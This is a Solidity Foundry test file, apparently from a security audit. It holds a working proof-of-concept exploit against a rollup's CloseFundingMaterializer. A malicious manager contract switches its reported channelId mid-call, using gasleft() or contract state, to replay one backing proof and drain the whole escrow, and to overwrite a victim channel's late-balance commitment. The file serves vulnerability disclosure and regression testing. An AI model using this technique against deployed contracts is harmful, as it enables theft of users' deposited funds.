// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";

import {ChannelSettlementManager} from "../src/ChannelSettlementManager.sol";
import {CloseFundingMaterializer} from "../src/CloseFundingMaterializer.sol";
import {IPinnedMleVerifierV2} from "../src/IPinnedMleVerifierV2.sol";
import {IntmaxRollup} from "../src/IntmaxRollup.sol";
import {MockPinnedMleVerifierV2} from "./helpers/MockPinnedMleVerifierV2.sol";

/// @dev Malicious Manager that exploits CloseFundingMaterializer re-querying `manager.channelId()`
///      three separate times in `materializeSignedHead()` without pinning it to the proof's `pi[0]`
///      and without enforcing a 1-to-1 manager<->channelId bijection in `bindManager()`.
contract ReplayChannelSwitchingManager {
    IntmaxRollup public registry;
    address public closeFundingMaterializer;
    ChannelSettlementManager.ChannelLifecycleStatus public channelStatus;
    uint64 public closeRequestGeneration = 1;
    bytes32 public finalizedCloseIntentDigest = bytes32(uint256(1));
    bytes32 public finalizedChannelFundIntmaxStateRoot;
    uint8 public finalizedTokenCount = 1;
    bytes32 public finalizedSettledTxChain;
    bytes32 public finalizedTokenFundsDigest;
    mapping(uint256 => uint32) private _registry;
    mapping(uint32 => uint256) private _amount;

    // Mode 0: fixed channelId (`primaryChannelId`)
    // Mode 1: gasleft-based switch (returns `primaryChannelId` while gasleft > `gasThreshold`,
    //         then `secondaryChannelId` once gasleft <= `gasThreshold`)
    // Mode 2: state-based switch (returns `victimChannelId` once
    //         `materializedChannelExit[primaryChannelId] != 0`)
    uint8 public mode;
    uint32 public primaryChannelId;
    uint32 public secondaryChannelId;
    uint32 public victimChannelId;
    uint256 public gasThreshold;

    constructor(uint32 primaryChannelId_, IntmaxRollup rollup, address materializer, bytes32 fundRoot) {
        primaryChannelId = primaryChannelId_;
        registry = rollup;
        closeFundingMaterializer = materializer;
        finalizedChannelFundIntmaxStateRoot = fundRoot;
    }

    function setFixedChannelId(uint32 id) external {
        mode = 0;
        primaryChannelId = id;
    }

    function setGasSwitch(uint32 firstId, uint32 secondId, uint256 threshold) external {
        mode = 1;
        primaryChannelId = firstId;
        secondaryChannelId = secondId;
        gasThreshold = threshold;
    }

    function setVictimSwitch(uint32 ownId, uint32 victimId) external {
        mode = 2;
        primaryChannelId = ownId;
        victimChannelId = victimId;
    }

    function channelId() external view returns (bytes4) {
        if (mode == 1) {
            return gasleft() > gasThreshold ? bytes4(primaryChannelId) : bytes4(secondaryChannelId);
        }
        if (mode == 2) {
            if (
                CloseFundingMaterializer(closeFundingMaterializer).materializedChannelExit(primaryChannelId)
                    != bytes32(0)
            ) {
                return bytes4(victimChannelId);
            }
            return bytes4(primaryChannelId);
        }
        return bytes4(primaryChannelId);
    }

    function finalizedTokenRegistry(uint256 i) external view returns (uint32) {
        return _registry[i];
    }

    function finalizedChannelFundAmount(uint32 tokenIndex) external view returns (uint256) {
        return _amount[tokenIndex];
    }

    function setFinalized(bytes32 chain, bytes32 tokenFundsDigest, uint32 tokenIndex, uint256 amount) external {
        finalizedSettledTxChain = chain;
        finalizedTokenFundsDigest = tokenFundsDigest;
        _registry[0] = tokenIndex;
        _amount[tokenIndex] = amount;
    }

    function setStatus(ChannelSettlementManager.ChannelLifecycleStatus status) external {
        channelStatus = status;
    }

    function freeze(CloseFundingMaterializer materializer, uint32 channelId_, uint64 generation) external {
        materializer.freezeFromManager(channelId_, generation);
    }

    function pull(IntmaxRollup rollup, uint256 amount) external {
        rollup.withdraw(amount);
    }

    receive() external payable {}
}

contract MaterializerReQueriedChannelIdEscrowDrainAndCursorHijackTest is Test {
    uint32 internal constant CHANNEL_A = 7;
    uint32 internal constant CHANNEL_B = 8;
    uint32 internal constant CHANNEL_VICTIM = 9;
    bytes32 internal constant GENESIS_ROOT = bytes32(uint256(0x1234));
    uint32 internal constant TOKEN_FUNDS_DIGEST_DOMAIN = 0x494d5446;

    IntmaxRollup internal rollup;
    CloseFundingMaterializer internal materializer;
    address internal user = makeAddr("depositor");

    function setUp() public {
        rollup = new IntmaxRollup(
            makeAddr("treasury"),
            IPinnedMleVerifierV2(address(new MockPinnedMleVerifierV2(block.chainid))),
            IPinnedMleVerifierV2(address(new MockPinnedMleVerifierV2(block.chainid))),
            GENESIS_ROOT,
            0.1 ether,
            0.001 ether
        );
        materializer = new CloseFundingMaterializer(
            rollup,
            IPinnedMleVerifierV2(address(new MockPinnedMleVerifierV2(block.chainid))),
            IPinnedMleVerifierV2(address(new MockPinnedMleVerifierV2(block.chainid))),
            IPinnedMleVerifierV2(address(new MockPinnedMleVerifierV2(block.chainid)))
        );
        vm.deal(user, 100 ether);
    }

    function _deposit(uint256 amount) internal {
        vm.prank(user);
        rollup.deposit{value: amount}(bytes32(uint256(0xABCD)), 0, amount, bytes32(0));
    }

    function _registerChannel(uint32 id) internal {
        bytes32[] memory pkGs = new bytes32[](2);
        bytes32[] memory pkBs = new bytes32[](2);
        bytes32[] memory regev = new bytes32[](2);
        address[] memory recipients = new address[](2);
        for (uint256 i = 0; i < 2; ++i) {
            pkGs[i] = bytes32(uint256(11 + i + uint256(id) * 100));
            pkBs[i] = bytes32(uint256(21 + i + uint256(id) * 100));
            regev[i] = bytes32(uint256(31 + i + uint256(id) * 100));
            recipients[i] = address(uint160(41 + i + uint256(id) * 100));
        }
        rollup.registerChannel(id, 0, 0, pkGs, pkBs, regev, recipients);
    }

    function _tokenFundsDigest(uint32[10] memory tokenRegistry, uint8 tokenCount, uint256[10] memory amounts)
        internal
        pure
        returns (bytes32)
    {
        bytes memory pre = abi.encodePacked(bytes4(TOKEN_FUNDS_DIGEST_DOMAIN));
        for (uint256 t = 0; t < 10; t++) {
            pre = abi.encodePacked(pre, tokenRegistry[t]);
        }
        pre = abi.encodePacked(pre, uint32(tokenCount));
        for (uint256 t = 0; t < 10; t++) {
            pre = abi.encodePacked(pre, amounts[t]);
        }
        return keccak256(pre);
    }

    function _putLimbs(uint256[] memory pi, uint256 offset, bytes32 value) internal pure {
        uint256 v = uint256(value);
        for (uint256 i = 0; i < 8; ++i) {
            pi[offset + i] = (v >> (32 * (7 - i))) & 0xffffffff;
        }
    }

    function _backingProof(uint32 cid, bytes32 chain, bytes32 tokenFundsDigest, bytes32 balanceCommit)
        internal
        pure
        returns (bytes memory)
    {
        uint256[] memory pi = new uint256[](35);
        pi[0] = cid;
        _putLimbs(pi, 1, chain);
        _putLimbs(pi, 9, tokenFundsDigest);
        _putLimbs(pi, 17, GENESIS_ROOT);
        pi[25] = 0;
        pi[26] = 0;
        _putLimbs(pi, 27, balanceCommit);
        return abi.encode(pi);
    }

    /// Attack Path 1: Replay ONE valid CloseAssetBacking proof for CHANNEL_A (5 ether)
    /// across CHANNEL_A and CHANNEL_B bound to the same malicious Manager, draining 10 ether
    /// (the entire Rollup escrow) and defeating the pass-3 H2 IMTF fix.
    function test_maliciousManagerDrainsEscrowByReplayingSingleBackingProofAcrossChannels() public {
        _registerChannel(CHANNEL_A);
        _registerChannel(CHANNEL_B);

        ReplayChannelSwitchingManager mgr =
            new ReplayChannelSwitchingManager(CHANNEL_A, rollup, address(materializer), GENESIS_ROOT);

        // Bind the SAME manager to both CHANNEL_A and CHANNEL_B (no channelOfManager check in bindManager).
        rollup.registerSettlementManager(address(mgr));
        mgr.setFixedChannelId(CHANNEL_B);
        rollup.registerSettlementManager(address(mgr));
        assertEq(materializer.managerOfChannel(CHANNEL_A), address(mgr));
        assertEq(materializer.managerOfChannel(CHANNEL_B), address(mgr));

        // Honest user deposits 10 ETH into Rollup escrow.
        _deposit(10 ether);
        assertEq(rollup.totalEscrowed(), 10 ether);

        // Freeze both channels.
        mgr.setStatus(ChannelSettlementManager.ChannelLifecycleStatus.ClosePending);
        mgr.setFixedChannelId(CHANNEL_A);
        mgr.freeze(materializer, CHANNEL_A, 1);
        mgr.setFixedChannelId(CHANNEL_B);
        mgr.freeze(materializer, CHANNEL_B, 1);
        mgr.setStatus(ChannelSettlementManager.ChannelLifecycleStatus.Closed);

        // ONE valid backing proof for CHANNEL_A attesting 5 ether.
        uint32[10] memory registry;
        uint256[10] memory amounts;
        amounts[0] = 5 ether;
        bytes32 chain = keccak256("channel-A-settled-chain");
        bytes32 tfd = _tokenFundsDigest(registry, 1, amounts);
        mgr.setFinalized(chain, tfd, 0, 5 ether);
        bytes memory proofA = _backingProof(CHANNEL_A, chain, tfd, keccak256("commit-A"));
        ChannelSettlementManager m = ChannelSettlementManager(payable(address(mgr)));

        // Attest proofA once for CHANNEL_A.
        mgr.setFixedChannelId(CHANNEL_A);
        materializer.attestSignedHeadBacking(m, proofA);

        // 1st materialization: CHANNEL_A receives 5 ether.
        materializer.materializeSignedHead(m, proofA);
        assertEq(rollup.pendingWithdrawals(address(mgr)), 5 ether);
        assertEq(rollup.totalEscrowed(), 5 ether);

        // 2nd materialization with the EXACT SAME proofA (pi[0] == CHANNEL_A):
        // Switch channelId() from CHANNEL_A to CHANNEL_B between _validateBackingPublicInputs
        // and _materialize using gasleft().
        // With a 300_000 gas stipend and threshold = 270_000, the first call observes gasleft > 270_000
        // (returning CHANNEL_A) and the second observes gasleft <= 270_000 (returning CHANNEL_B).
        mgr.setGasSwitch(CHANNEL_A, CHANNEL_B, 270_000);
        materializer.materializeSignedHead{gas: 300_000}(m, proofA);

        // Both CHANNEL_A and CHANNEL_B materialized from ONE 5-ether proof -> 10 ether drained.
        assertEq(rollup.pendingWithdrawals(address(mgr)), 10 ether);
        assertEq(rollup.totalEscrowed(), 0);

        mgr.pull(rollup, 10 ether);
        assertEq(address(mgr).balance, 10 ether, "Escrow completely drained by replaying single backing proof");
    }

    /// Attack Path 2: Even when bound to ONLY ONE channel (CHANNEL_A), a malicious
    /// Manager overwrites an honest victim channel's `lateBalanceStateCommitment` and
    /// `lateBalanceAnchorBlock` during `materializeSignedHead()` without any gasleft() trick,
    /// permanently freezing the victim's late-incoming and late-deposit recovery lanes.
    function test_maliciousManagerOverwritesVictimLateBalanceCursor() public {
        _registerChannel(CHANNEL_VICTIM);
        _registerChannel(CHANNEL_A);

        // Victim channel (honest manager) closes and materializes with its legitimate late cursor.
        ReplayChannelSwitchingManager victimMgr =
            new ReplayChannelSwitchingManager(CHANNEL_VICTIM, rollup, address(materializer), GENESIS_ROOT);
        rollup.registerSettlementManager(address(victimMgr));
        _deposit(10 ether);

        victimMgr.setStatus(ChannelSettlementManager.ChannelLifecycleStatus.ClosePending);
        victimMgr.freeze(materializer, CHANNEL_VICTIM, 1);
        victimMgr.setStatus(ChannelSettlementManager.ChannelLifecycleStatus.Closed);

        uint32[10] memory regV;
        uint256[10] memory amtV;
        amtV[0] = 1 ether;
        bytes32 chainV = keccak256("victim-chain");
        bytes32 tfdV = _tokenFundsDigest(regV, 1, amtV);
        bytes32 victimCommit = keccak256("victim-late-balance-commitment");
        victimMgr.setFinalized(chainV, tfdV, 0, 1 ether);
        bytes memory proofV = _backingProof(CHANNEL_VICTIM, chainV, tfdV, victimCommit);
        materializer.attestSignedHeadBacking(ChannelSettlementManager(payable(address(victimMgr))), proofV);
        materializer.materializeSignedHead(ChannelSettlementManager(payable(address(victimMgr))), proofV);

        assertEq(materializer.lateBalanceStateCommitment(CHANNEL_VICTIM), victimCommit);

        // Attacker binds a malicious Manager to ONLY CHANNEL_A.
        ReplayChannelSwitchingManager attackerMgr =
            new ReplayChannelSwitchingManager(CHANNEL_A, rollup, address(materializer), GENESIS_ROOT);
        rollup.registerSettlementManager(address(attackerMgr));
        attackerMgr.setStatus(ChannelSettlementManager.ChannelLifecycleStatus.ClosePending);
        attackerMgr.freeze(materializer, CHANNEL_A, 1);
        attackerMgr.setStatus(ChannelSettlementManager.ChannelLifecycleStatus.Closed);

        uint32[10] memory regA;
        uint256[10] memory amtA;
        amtA[0] = 1 wei;
        bytes32 chainA = keccak256("attacker-chain");
        bytes32 tfdA = _tokenFundsDigest(regA, 1, amtA);
        bytes32 poisonCommit = keccak256("attacker-poison-commitment");
        attackerMgr.setFinalized(chainA, tfdA, 0, 1 wei);
        bytes memory proofA = _backingProof(CHANNEL_A, chainA, tfdA, poisonCommit);
        materializer.attestSignedHeadBacking(ChannelSettlementManager(payable(address(attackerMgr))), proofA);

        // Switch channelId() to CHANNEL_VICTIM once materializedChannelExit[CHANNEL_A] is set.
        attackerMgr.setVictimSwitch(CHANNEL_A, CHANNEL_VICTIM);
        materializer.materializeSignedHead(ChannelSettlementManager(payable(address(attackerMgr))), proofA);

        // Victim channel's lateBalanceStateCommitment is now overwritten with attacker's commitment.
        assertEq(
            materializer.lateBalanceStateCommitment(CHANNEL_VICTIM),
            poisonCommit,
            "Victim channel lateBalanceStateCommitment was overwritten by unrelated channel"
        );
    }
}
